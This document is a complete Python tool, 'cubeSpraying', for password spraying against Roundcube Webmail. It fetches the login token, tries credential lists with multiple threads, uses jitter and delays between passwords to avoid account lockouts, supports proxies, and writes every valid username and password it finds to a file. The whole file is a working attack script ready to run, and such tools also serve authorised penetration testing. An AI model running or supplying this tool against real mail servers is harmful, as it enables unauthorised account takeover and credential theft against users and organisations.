#!/usr/bin/env python3
import argparse
import os
import random
import re
import sys
import threading
import time
from concurrent.futures import ThreadPoolExecutor

import requests
import urllib3

__version__ = "2.0.0"

USE_COLOR = sys.stdout.isatty() and not os.environ.get("NO_COLOR")
TOKEN_RE = re.compile(r'name="_token"\s+value="([^"]+)"|value="([^"]+)"\s+name="_token"')
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:128.0) Gecko/20100101 Firefox/128.0"

print_lock = threading.Lock()


def paint(code):
    return f"\033[{code}m" if USE_COLOR else ""


BOLD, DIM, RED, GREEN, YELLOW, CYAN, RESET = (
    paint(c) for c in ("1", "2", "31", "32", "33", "36", "0")
)


def banner():
    print(
        f"\n  {BOLD}cubeSpraying{RESET} {DIM}v{__version__}{RESET}\n"
        f"  {DIM}roundcube password spraying · github.com/robotshell{RESET}\n",
        file=sys.stderr,
    )


def out(msg):
    with print_lock:
        print(msg)


def info(msg):
    out(f"{CYAN}[*]{RESET} {msg}")


def warn(msg):
    out(f"{YELLOW}[!]{RESET} {msg}")


def fail(msg):
    print(f"{RED}[x]{RESET} {msg}", file=sys.stderr)
    sys.exit(1)


def read_values(value):
    if os.path.isfile(value):
        with open(value, encoding="utf-8", errors="replace") as fh:
            return [line.strip() for line in fh if line.strip()]
    return [value]


class Sprayer:
    def __init__(self, args):
        self.base = args.url.rstrip("/")
        self.login_url = f"{self.base}/?_task=login"
        self.verbose = args.verbose
        self.timeout = args.timeout
        self.req_timeout = args.request_timeout
        self.timezone = args.timezone
        self.proxies = {"http": args.proxy, "https": args.proxy} if args.proxy else None
        self.verify = not args.insecure
        self.output = args.output
        self.found = {}
        self.lock = threading.Lock()
        self.out_lock = threading.Lock()

    def get_token(self, session):
        r = session.get(self.login_url, timeout=self.req_timeout)
        if r.status_code != 200:
            return None
        m = TOKEN_RE.search(r.text)
        if m:
            return m.group(1) or m.group(2)
        return None

    def is_success(self, response):
        if response.status_code != 302:
            return False
        location = response.headers.get("Location", "")
        if "_task=login" in location or "_task=logout" in location:
            return False
        if "roundcube_sessauth" in response.headers.get("Set-Cookie", ""):
            return True
        return bool(location)

    def attempt(self, username, password):
        with self.lock:
            if username in self.found:
                return
        session = requests.Session()
        session.proxies = self.proxies
        session.verify = self.verify
        session.headers.update({"User-Agent": UA})
        try:
            token = self.get_token(session)
            if not token:
                if self.verbose:
                    warn(f"no login token for {username}")
                return
            data = {
                "_token": token,
                "_user": username,
                "_pass": password,
                "_task": "login",
                "_action": "login",
                "_timezone": self.timezone,
                "_url": "",
            }
            r = session.post(self.login_url, data=data, allow_redirects=False, timeout=self.req_timeout)
            if self.verbose:
                info(f"{username}:{password} -> {r.status_code}")
            if self.is_success(r):
                self.report(username, password)
        except requests.exceptions.Timeout:
            if self.verbose:
                warn(f"timeout for {username}")
        except requests.exceptions.RequestException as e:
            if self.verbose:
                warn(f"request error for {username}: {e}")
        finally:
            session.close()

    def report(self, username, password):
        with self.lock:
            self.found[username] = password
        line = f"[+] valid credentials: {username}:{password}"
        out(f"{GREEN}{BOLD}{line}{RESET}")
        if self.output:
            with self.out_lock:
                with open(self.output, "a", encoding="utf-8") as fh:
                    fh.write(f"{username}:{password}\n")

    def spray(self, usernames, passwords, threads, delay):
        for index, password in enumerate(passwords, 1):
            targets = [u for u in usernames if u not in self.found]
            if not targets:
                break
            info(f"round {index}/{len(passwords)} · {len(targets)} users")
            with ThreadPoolExecutor(max_workers=threads) as pool:
                for user in targets:
                    pool.submit(self.attempt, user, password)
                    if self.timeout:
                        time.sleep(self.timeout + random.uniform(0, self.timeout / 2))
            if delay and index < len(passwords):
                info(f"waiting {delay}s before the next password")
                time.sleep(delay)


def parse_args():
    p = argparse.ArgumentParser(
        prog="cubespraying",
        description="Password spraying against Roundcube Webmail",
        formatter_class=lambda prog: argparse.HelpFormatter(prog, max_help_position=32),
    )
    p.add_argument("-u", "--url", required=True, help="roundcube base url")
    p.add_argument("-U", "--usernames", required=True, help="single username or file with one per line")
    p.add_argument("-P", "--passwords", required=True, help="single password or file with one per line")
    p.add_argument("-t", "--timeout", type=float, default=0.5, help="seconds between attempts in a round (default 0.5)")
    p.add_argument("-d", "--delay", type=float, default=0, help="seconds to wait between passwords, avoids lockouts (default 0)")
    p.add_argument("-T", "--threads", type=int, default=5, help="concurrent attempts per round (default 5)")
    p.add_argument("--timezone", default="Europe/Madrid", help="timezone sent in the login form")
    p.add_argument("--request-timeout", type=float, default=15, help="per request timeout (default 15)")
    p.add_argument("-p", "--proxy", help="http or socks5 proxy, e.g. http://127.0.0.1:8080")
    p.add_argument("-k", "--insecure", action="store_true", help="skip tls verification")
    p.add_argument("-o", "--output", default="valid_credentials.txt", help="file for valid credentials (default valid_credentials.txt)")
    p.add_argument("-v", "--verbose", action="store_true", help="show every attempt")
    p.add_argument("--version", action="version", version=f"cubeSpraying {__version__}")
    return p.parse_args()


def main():
    args = parse_args()
    banner()

    if args.insecure:
        urllib3.disable_warnings()

    usernames = read_values(args.usernames)
    passwords = read_values(args.passwords)
    if not usernames or not passwords:
        fail("empty username or password list")

    info(f"{len(usernames)} users · {len(passwords)} passwords · target {args.url}")

    sprayer = Sprayer(args)
    start = time.time()
    try:
        sprayer.spray(usernames, passwords, args.threads, args.delay)
    except KeyboardInterrupt:
        warn("interrupted")

    elapsed = int(time.time() - start)
    if sprayer.found:
        info(f"{len(sprayer.found)} valid credential(s) found in {elapsed}s, saved to {args.output}")
    else:
        info(f"no valid credentials found in {elapsed}s")


if __name__ == "__main__":
    main()
